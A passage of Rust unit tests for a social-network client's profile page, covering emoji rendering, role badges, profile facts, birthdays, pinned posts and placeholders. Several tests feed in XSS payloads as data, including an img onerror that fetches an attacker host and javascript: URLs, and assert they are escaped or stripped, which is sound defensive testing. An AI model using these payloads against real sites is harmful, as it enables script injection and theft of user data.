        let html = render_profile_with_fields(account, fields);
        assert!(
            html.contains("src=\"https://cdn.test/pixiv.png\""),
            "{html}"
        );
        assert!(
            html.contains("src=\"https://cdn.test/booth.png\""),
            "{html}"
        );
        assert!(
            html.contains("href=\"https://pixiv.net/users/1\""),
            "{html}"
        );
        assert!(html.contains(":unicode_1d54f_bg_black:"), "{html}");
        assert!(html.contains(":missing:"), "{html}");
        assert!(!html.contains("<b>Not markup</b>"), "{html}");
        assert!(html.contains("&lt;b&gt;Not markup&lt;/b&gt;"), "{html}");
    }

    #[test]
    fn profile_page_draws_account_emojis_in_the_name_and_the_bio() {
        let mut account = account_with_picture();
        account.display_name = ":blob: <b>Alice</b>".to_owned();
        account.note = "<p>bio :blob:</p>".to_owned();
        account.emojis = vec![nodus_client_core::model::CustomEmoji {
            shortcode: "blob".to_owned(),
            url: "https://cdn.test/blob.png".to_owned(),
            static_url: None,
        }];
        let html = render_profile(account);
        assert_eq!(
            html.matches("src=\"https://cdn.test/blob.png\"").count(),
            2,
            "the name and bio each expand the emoji: {html}"
        );
        assert!(html.contains("&lt;b&gt;Alice&lt;/b&gt;"), "{html}");
        assert!(!html.contains("<b>"), "{html}");
    }

    #[test]
    fn profile_page_sanitizes_account_note_xss() {
        let rendered = render_profile_note(
            "<p>bio</p><img src=x onerror=\"fetch('https://attacker.tld')\"><script>steal()</script>",
        );
        assert!(!rendered.contains("onerror"), "{rendered}");
        assert!(!rendered.contains("attacker.tld"), "{rendered}");
        assert!(!rendered.contains("<script"), "{rendered}");
        assert!(rendered.contains("<p>bio</p>"), "{rendered}");
    }

    #[test]
    fn the_owner_gets_one_door_into_settings_and_no_controls_on_the_page() {
        let html = render_owned_profile();
        assert!(html.contains(r"data-profile-owner-door"), "{html}");
        assert_eq!(
            html.matches(r#"href="/settings/profile""#).count(),
            1,
            "the door is one link, to the settings section that owns the account pictures: {html}"
        );
        assert!(
            !html.contains(r#"href="/settings/styling/editor""#),
            "the profile links to Settings, not over it into the editor: {html}"
        );
        // The four controls are gone; only the door into Settings is left, so a reader who
        // wants to change a picture has exactly one place to go.
        for control in [
            "Change profile picture",
            "Change header image",
            "Add a left side banner",
            "Add a right side banner",
        ] {
            assert!(
                !html.contains(control),
                "{control} still on the page: {html}"
            );
        }
    }

    #[test]
    fn a_strangers_profile_paints_no_door_and_no_controls() {
        let html = render_profile(account_with_picture());
        assert!(!html.contains("data-profile-owner-door"), "{html}");
        for label in [
            "Change profile picture",
            "Change header image",
            "Add a left side banner",
            "Add a right side banner",
        ] {
            assert!(
                !html.contains(label),
                "{label} on a stranger's profile: {html}"
            );
        }
    }
    fn role(
        name: &str,
        badge: bool,
        color: Option<&str>,
        icon_url: Option<&str>,
        description: &str,
    ) -> AccountRole {
        AccountRole {
            name: name.to_owned(),
            color: color.map(str::to_owned),
            icon_url: icon_url.map(str::to_owned),
            icon_blurhash: None,
            description: description.to_owned(),
            badge,
        }
    }

    #[test]
    fn profile_shows_remote_badges_including_age_gates_and_keeps_roles_distinct() {
        let mut account = account_with_picture();
        account.acct = "ada@remote.example".to_owned();
        account.roles = vec![
            role(
                "18+",
                true,
                Some("#ff0000"),
                Some("https://cdn.test/18.png"),
                "Adults only",
            ),
            role("crossed-18", true, None, None, "Crossed 18"),
            role(
                "<b>Bad</b>",
                true,
                Some("#fff; background:url(javascript:alert(1))"),
                Some("javascript:alert(1)"),
                "<script>alert(1)</script>",
            ),
            role("", true, None, None, ""),
            role("Moderator", false, None, None, "Guides the community"),
        ];
        let html = render_profile(account);
        assert!(html.contains("aria-label=\"Profile badges\""), "{html}");
        assert!(html.contains("data-profile-badges"), "{html}");
        assert!(html.contains("18+"), "{html}");
        assert!(html.contains("crossed-18"), "{html}");
        assert!(html.contains("title=\"Adults only\""), "{html}");
        assert!(html.contains("src=\"https://cdn.test/18.png\""), "{html}");
        assert!(html.contains("--role-color: #ff0000"), "{html}");
        assert!(html.contains("data-profile-roles"), "{html}");
        assert!(html.contains("Moderator"), "{html}");
        assert!(html.contains("Guides the community"), "{html}");
        // Plain text is escaped and untrusted colours/icons never reach the document.
        assert!(!html.contains("<script"), "{html}");
        assert!(!html.contains("<b>Bad</b>"), "{html}");
        assert!(html.contains("&lt;b&gt;Bad&lt;/b&gt;"), "{html}");
        assert!(!html.contains("javascript:"), "{html}");
        assert!(!html.contains("background:url"), "{html}");
    }

    #[test]
    fn profile_shows_every_local_tag_as_a_tag_badge() {
        let mut account = account_with_picture();
        account.acct = "ada".to_owned();
        account.roles = vec![
            role("Rust", true, None, None, ""),
            role("Art", true, None, None, ""),
            role("Community", true, None, None, ""),
        ];
        let html = render_profile(account);
        assert!(html.contains("aria-label=\"Profile tags\""), "{html}");
        assert!(html.contains("data-local-account=\"true\""), "{html}");
        for tag in ["Rust", "Art", "Community"] {
            assert!(html.contains(tag), "{tag} missing: {html}");
        }
        assert!(!html.contains("+1"), "the profile caps no tags: {html}");
        assert!(!html.contains("aria-label=\"Profile badges\""), "{html}");
    }

    #[test]
    fn profile_skips_empty_roles_and_draws_no_badge_wrapper_without_them() {
        let mut account = account_with_picture();
        account.roles = vec![role("   ", true, None, None, "")];
        let html = render_profile(account);
        assert!(!html.contains("data-profile-badges"), "{html}");
        assert!(!html.contains("data-role-chip"), "{html}");
    }

    #[test]
    fn profile_shows_published_facts_and_escapes_them() {
        let mut account = account_with_picture();
        account.created_at = Some("2024-03-05T12:34:56.000Z".to_owned());
        account.language = Some("en".to_owned());
        account.location = Some("<b>Oslo</b>".to_owned());
        account.birthday = Some("1990-04-12".to_owned());
        let html = render_profile(account);
        assert!(html.contains("data-profile-facts"), "{html}");
        assert!(html.contains("Joined"), "{html}");
        assert!(html.contains("2024-03-05"), "{html}");
        assert!(html.contains("Language"), "{html}");
        assert!(html.contains(">en<"), "{html}");
        assert!(html.contains("Location"), "{html}");
        assert!(html.contains("&lt;b&gt;Oslo&lt;/b&gt;"), "{html}");
        assert!(!html.contains("<b>Oslo</b>"), "{html}");
        assert!(html.contains("Birthday"), "{html}");
        assert!(html.contains("1990-04-12"), "{html}");
    }

    #[test]
    fn yearless_misskey_birthdays_omit_placeholder_year() {
        assert_eq!(super::format_birthday("0003-11-18"), "11-18");
        assert_eq!(super::format_birthday("0000-01-02"), "01-02");
        assert_eq!(super::format_birthday("1899-12-31"), "12-31");
        assert_eq!(super::format_birthday("1900-01-01"), "1900-01-01");
        assert_eq!(super::format_birthday("1990-04-12"), "1990-04-12");

        let mut account = account_with_picture();
        account.birthday = Some("0003-11-18".to_owned());
        let html = render_profile(account);
        assert!(html.contains("Birthday"), "{html}");
        assert!(html.contains(">11-18<"), "{html}");
        assert!(!html.contains("0003-11-18"), "{html}");
    }

    #[test]
    fn a_profile_without_published_facts_draws_no_facts_row() {
        let html = render_profile(account_with_picture());
        assert!(!html.contains("data-profile-facts"), "{html}");
        assert!(!html.contains("Joined"), "{html}");
    }

    fn test_status(id: &str, pinned: bool) -> Status {
        Status {
            id: id.to_owned(),
            created_at: "2026-01-01T00:00:00Z".to_owned(),
            content: format!("<p>{id}</p>"),
            visibility: Visibility::Public,
            account: account_with_picture(),
            favourites_count: 0,
            reblogs_count: 0,
            replies_count: 0,
            favourited: false,
            reblogged: false,
            bookmarked: false,
            reblog: None,
            quote: None,
            in_reply_to_id: None,
            group_id: None,
            emojis: Vec::new(),
            url: None,
            sensitive: false,
            spoiler_text: String::new(),
            language: None,
            content_format: None,
            content_source: None,
            media_attachments: Vec::new(),
            mentions: Vec::new(),
            tags: Vec::new(),
            poll: None,
            edited_at: None,
            pinned: pinned.then_some(true),
            card: None,
            reactions: Vec::new(),
            viewer_reaction: None,
            place: None,
            event: None,
        }
    }

    #[test]
    fn profile_draws_pinned_statuses_above_the_timeline_without_duplicating_them() {
        let card: crate::components::CardRenderer = std::sync::Arc::new(|status, _| {
            leptos::view! { <div data-card-status=status.id.clone()></div> }.into_any()
        });
        let html = Owner::new().with(|| {
            ProfilePage(ProfilePageProps {
                account: Signal::stored(account_with_picture()),
                relationship: Signal::stored(None),
                statuses: Signal::stored(vec![test_status("p1", true), test_status("r1", false)]),
                pinned_statuses: Signal::stored(vec![test_status("p1", true)]),
                show_statuses: Signal::stored(true),
                tabs: None,
                after: None,
                card: Some(card),
                age_of: None,
                on_follow: None,
                on_mute: None,
                on_block: None,
                on_avatar: None,
                show_verbs: Signal::stored(false),
                fields: None,
                owner: Signal::stored(false),
                banners: None,
                loading: Signal::stored(false),
            })
            .to_html()
        });
        let pinned_at = html.find("data-profile-pinned").expect("pinned section");
        let pinned_card = html.find(r#"data-card-status="p1""#).expect("pinned card");
        let regular_card = html.find(r#"data-card-status="r1""#).expect("regular card");
        assert!(
            pinned_at < pinned_card,
            "pinned card sits under the pinned section: {html}"
        );
        assert!(
            pinned_card < regular_card,
            "pinned card precedes regular cards: {html}"
        );
        assert_eq!(
            html.matches(r#"data-card-status="p1""#).count(),
            1,
            "the pinned status is not repeated in the regular list: {html}"
        );
    }

    #[test]
    fn profile_avatar_and_banner_paint_blurhash_placeholders() {
        let mut account = account_with_picture();
        account.avatar_blurhash = Some("LEHV6nWB2yk8pyo0adR*.7kCMdnj".to_owned());
        account.banner_blurhash = Some("LKO2?U%2Tw=w]~RBVZRi};RPxuwH".to_owned());
        let html = render_profile(account);
        assert!(html.contains("background-image: url("), "{html}");
        assert!(html.contains("background-size: 100% 100%"), "{html}");
        assert!(html.contains("data:image/png;base64,"), "{html}");
        assert_eq!(html.matches("background-image: url(").count(), 2, "{html}");
    }
}
